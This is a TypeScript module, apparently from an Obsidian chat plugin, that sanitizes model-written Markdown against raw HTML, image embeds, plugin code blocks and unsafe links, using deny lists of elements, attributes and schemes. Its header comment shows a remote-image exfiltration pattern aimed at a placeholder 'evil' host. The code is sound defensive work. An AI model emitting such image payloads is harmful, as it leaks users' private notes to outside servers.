import { t } from '../i18n';

/**
 * Makes model-written Markdown safe to render in the chat with Obsidian's
 * Markdown renderer.
 *
 * Threats handled:
 * - Data exfiltration through remote images (`![](https://evil/?q=<note text>)`)
 *   which the renderer would fetch automatically.
 * - Raw HTML (`<img>`, `<iframe>`, event handlers, …).
 * - Embeds (`![[Other note]]`) that would pull unshared note content into the view.
 * - Code blocks whose language triggers a plugin processor (e.g. `dataviewjs`),
 *   which could execute code or query the vault.
 *
 * Math stays renderable for MathJax: `\(…\)` and `\[…\]` are rewritten to
 * Obsidian's `$…$` and `$$…$$`, and inside math `<` and `>` become `\lt` and
 * `\gt` instead of HTML entities (which MathJax would print literally).
 *
 * The security guarantee does not depend on recognizing code spans, code
 * blocks or other Markdown context correctly: a final pass over the whole text
 * ({@link neutralizeMarkup}) puts an invisible {@link NEUTRALIZER} into every
 * `<` that could open a tag, every `![` and after every inline backtick run.
 * No Markdown parser turns the result into HTML, an image or a plugin code
 * span, whatever it considers code. The renderer removes the neutralizers from
 * the displayed text afterwards ({@link restoreNeutralized}).
 */

/**
 * Invisible character (zero-width space) that breaks Markdown and HTML
 * syntax without changing what the text looks like.
 */
export const NEUTRALIZER = '​';

const SAFE_CODE_LANGUAGES = new Set([
  'text', 'txt', 'plain', 'markdown', 'md', 'js', 'javascript', 'ts', 'typescript', 'jsx', 'tsx', 'json', 'yaml', 'yml',
  'toml', 'ini', 'xml', 'html', 'css', 'scss', 'python', 'py', 'bash', 'sh', 'shell', 'powershell', 'ps1', 'sql', 'java',
  'kotlin', 'c', 'cpp', 'csharp', 'cs', 'go', 'rust', 'ruby', 'php', 'swift', 'dart', 'diff', 'latex', 'tex', 'r',
]);

/**
 * Container prefix of a line (indentation, blockquote markers and list
 * markers) followed by a run of three or more backticks or tildes: a line
 * that may open or close a fenced code block, also inside quotes and lists.
 */
const FENCE = /^((?:[ \t>]|(?:[-+*]|\d{1,9}[.)])[ \t])*)(`{3,}|~{3,})(.*)$/;

/**
 * Matches a fence line, or returns `null`. A backtick fence's info string
 * cannot contain backticks; such a line is inline code, not a fence.
 */
function matchFence(line: string): RegExpExecArray | null {
  const match = FENCE.exec(line);
  return match && !(match[2][0] === '`' && match[3].includes('`')) ? match : null;
}

interface MathState {
  /** Closing delimiter of a display formula that spans lines, if one is open. */
  display: '$$' | '\\]' | null;
}

/**
 * Sanitizes Markdown produced by the model before it is rendered.
 *
 * @param markdown - Untrusted Markdown text.
 * @returns Markdown without raw HTML, remote or local embeds, with neutralized code block languages and normalized math delimiters.
 */
export function sanitizeChatMarkdown(markdown: string): string {
  const lines = markdown.replace(/\r\n?/g, '\n').split('\n');
  const out: string[] = [];
  let fence: { marker: string } | null = null;
  const math: MathState = { display: null };

  for (const line of lines) {
    const fenceMatch = matchFence(line);
    if (fence) {
      if (fenceMatch && fenceMatch[2][0] === fence.marker[0] && fenceMatch[2].length >= fence.marker.length && fenceMatch[3].trim() === '') {
        fence = null;
      }
      out.push(line);
      continue;
    }
    if (fenceMatch && !math.display) {
      fence = { marker: fenceMatch[2] };
      const info = fenceMatch[3].trim().split(/\s+/)[0]?.toLowerCase() ?? '';
      const language = SAFE_CODE_LANGUAGES.has(info) ? info : info.length > 0 ? 'text' : '';
      out.push(`${fenceMatch[1]}${fenceMatch[2]}${language}`);
      continue;
    }
    out.push(sanitizeLine(line, math));
  }
  if (math.display) {
    out.push('$$');
  }
  if (fence) {
    out.push(fence.marker);
  }
  return neutralizeMarkup(out.join('\n'));
}

/**
 * Context-free last line of defense, applied to the whole text after every
 * other step: whatever a parser considers code or text, the result contains
 * no `<` that can open a tag, no `![` and no inline code that starts with a
 * plugin prefix such as Dataview's `=` or `$=`. Every line that may open a
 * fenced code block (also inside blockquotes and lists) gets a safe language.
 *
 * @param markdown - Markdown after the line-based sanitizing.
 * @returns Markdown with neutralizers; looks the same once rendered.
 */
export function neutralizeMarkup(markdown: string): string {
  return markdown
    .split('\n')
    .map((line) => {
      const fence = matchFence(line);
      if (fence) {
        const info = fence[3].trim();
        const language = info.split(/\s+/)[0]?.toLowerCase() ?? '';
        const safeInfo = language.length === 0 || SAFE_CODE_LANGUAGES.has(language) ? fence[3] : 'text';
        return neutralizeInline(fence[1]) + fence[2] + neutralizeInline(safeInfo);
      }
      return neutralizeInline(line);
    })
    .join('\n');
}

function neutralizeInline(text: string): string {
  return (
    text
      // Every tag, comment, declaration and processing instruction starts like this.
      .replace(/<(?=[A-Za-z/!?])/g, `<${NEUTRALIZER}`)
      // Images and embeds: "!" directly followed by "[".
      .replace(/!(?=\[)/g, `!${NEUTRALIZER}`)
      // Inline code: the first character of every code span becomes invisible, so
      // post-processors of other plugins never see their prefix (e.g. "$=").
      .replace(/(`+)( ?)/g, `$1$2${NEUTRALIZER}`)
  );
}

/**
 * Removes the neutralizers from rendered text so copied text and code are clean.
 *
 * @param text - Text content of a rendered node.
 * @returns The text without neutralizers.
 */
export function restoreNeutralized(text: string): string {
  return text.split(NEUTRALIZER).join('');
}

/**
 * Tells whether a link in rendered chat Markdown may stay clickable: web and
 * mail addresses and links within the page. Other schemes (`obsidian://`,
 * `file://`, `javascript:`, …) could trigger actions or open local files.
 *
 * @param href - The link's `href` attribute.
 * @returns `true` if the link is safe to keep.
 */
export function isSafeLinkHref(href: string): boolean {
  const value = href.trim();
  if (value.startsWith('#')) {
    return true;
  }
  return /^(?:https?:\/\/|mailto:)/i.test(value);
}

/**
 * Elements that load remote resources, run code or change the page; removed
 * from rendered chat Markdown. SVG `<use>` is handled by {@link isLocalReference}:
 * formula renderers point it at glyphs in the same page.
 */
export const UNSAFE_ELEMENTS = 'img, picture, source, iframe, frame, frameset, video, audio, track, object, embed, applet, script, noscript, link, style, meta, base, form, input:not([type="checkbox"]), textarea, select, button:not(.copy-code-button), image, feImage, foreignObject, svg a';

/**
 * Tells whether a reference stays inside the page (`#id`), so following it
 * loads nothing from elsewhere.
 *
 * @param value - Value of an `href` or `xlink:href` attribute.
 * @returns `true` for a fragment reference.
 */
export function isLocalReference(value: string): boolean {
  return /^#[^\s]*$/.test(value.trim());
}

/**
 * Tells whether an attribute of a rendered element must be removed because
 * it could load a remote resource or run code.
 *
 * @param name - Attribute name.
 * @param value - Attribute value.
 * @returns `true` if the attribute is unsafe.
 */
export function isUnsafeAttribute(name: string, value: string): boolean {
  const lower = name.toLowerCase();
  if (lower.startsWith('on')) {
    return true;
  }
  if (['src', 'srcset', 'poster', 'background', 'ping', 'action', 'formaction', 'data', 'codebase', 'lowsrc', 'dynsrc'].includes(lower)) {
    return true;
  }
  if (lower === 'xlink:href') {
    return !isLocalReference(value);
  }
  if (lower === 'style') {
    return /url\s*\(|image-set|@import|expression\s*\(/i.test(value);
  }
  return false;
}

/**
 * Makes formula source safe without breaking it: `<` and `>` become MathJax's
 * `\lt` and `\gt`, so no HTML tag can start inside math.
 *
 * @param tex - Formula source.
 * @returns Escaped formula source.
 */
export function escapeMath(tex: string): string {
  return tex.replace(/</g, '\\lt ').replace(/>/g, '\\gt ');
}

function sanitizeLine(line: string, math: MathState): string {
  let out = '';
  let text = '';
  const flush = (): void => {
    out += sanitizeText(text);
    text = '';
  };
  let i = 0;
  while (i < line.length) {
    if (math.display) {
      const end = line.indexOf(math.display, i);
      if (end === -1) {
        out += escapeMath(line.slice(i));
        return out;
      }
      out += `${escapeMath(line.slice(i, end))}$$`;
      i = end + math.display.length;
      math.display = null;
      continue;
    }
    const ch = line[i];
    const next = line[i + 1];
    if (ch === '`') {
      const run = /^`+/.exec(line.slice(i))?.[0] ?? '`';
      const close = findCodeSpanEnd(line, i + run.length, run.length);
      if (close !== -1) {
        flush();
        out += line.slice(i, close + run.length);
        i = close + run.length;
      } else {
        text += run;
        i += run.length;
      }
      continue;
    }
    if (ch === '\\' && (next === '$' || next === '\\')) {
      text += ch + next;
      i += 2;
      continue;
    }
    if (ch === '\\' && next === '[') {
      flush();
      out += '$$';
      math.display = '\\]';
      i += 2;
      continue;
    }
    if (ch === '\\' && next === '(') {
      const close = line.indexOf('\\)', i + 2);
      if (close !== -1) {
        flush();
        out += `$${escapeMath(line.slice(i + 2, close).trim())}$`;
        i = close + 2;
        continue;
      }
    }
    if (ch === '$' && next === '$') {
      flush();
      out += '$$';
      math.display = '$$';
      i += 2;
      continue;
    }
    if (ch === '$') {
      const close = findInlineMathEnd(line, i + 1);
      if (close !== -1) {
        flush();
        out += `$${escapeMath(line.slice(i + 1, close))}$`;
        i = close + 1;
        continue;
      }
    }
    text += ch;
    i++;
  }
  flush();
  return out;
}

/** CommonMark code span: closed by a backtick run of exactly the opening length. */
function findCodeSpanEnd(line: string, from: number, length: number): number {
  let i = from;
  while (i < line.length) {
    if (line[i] !== '`') {
      i++;
      continue;
    }
    let j = i;
    while (j < line.length && line[j] === '`') {
      j++;
    }
    if (j - i === length) {
      return i;
    }
    i = j;
  }
  return -1;
}

/**
 * Inline math as Obsidian (and Pandoc) detect it: the opening `$` is followed
 * by a non-space, the closing `$` is preceded by a non-space and not followed
 * by a digit, so prices like "$5 and $10" stay text.
 */
function findInlineMathEnd(line: string, from: number): number {
  if (from >= line.length || /\s/.test(line[from])) {
    return -1;
  }
  for (let i = from; i < line.length; i++) {
    if (line[i] === '\\') {
      i++;
      continue;
    }
    if (line[i] === '$') {
      if (/\s/.test(line[i - 1]) || /\d/.test(line[i + 1] ?? '')) {
        return -1;
      }
      return i;
    }
  }
  return -1;
}

function imageLabel(alt: string): string {
  return t('chat.image', { alt: alt || t('chat.imageUntitled') });
}

function sanitizeText(text: string): string {
  // Raw HTML is handled by neutralizeMarkup for the whole text; here images and embeds become readable links.
  return text
    .replace(/!\[\[([^\]]*)\]\]/g, '[[$1]]')
    .replace(/!\[([^\]]*)\]\(([^)]*)\)/g, (_m, alt: string, url: string) => `[${imageLabel(alt)}](${url})`)
    .replace(/!\[([^\]]*)\]\[([^\]]*)\]/g, (_m, alt: string, ref: string) => `[${imageLabel(alt)}][${ref}]`);
}
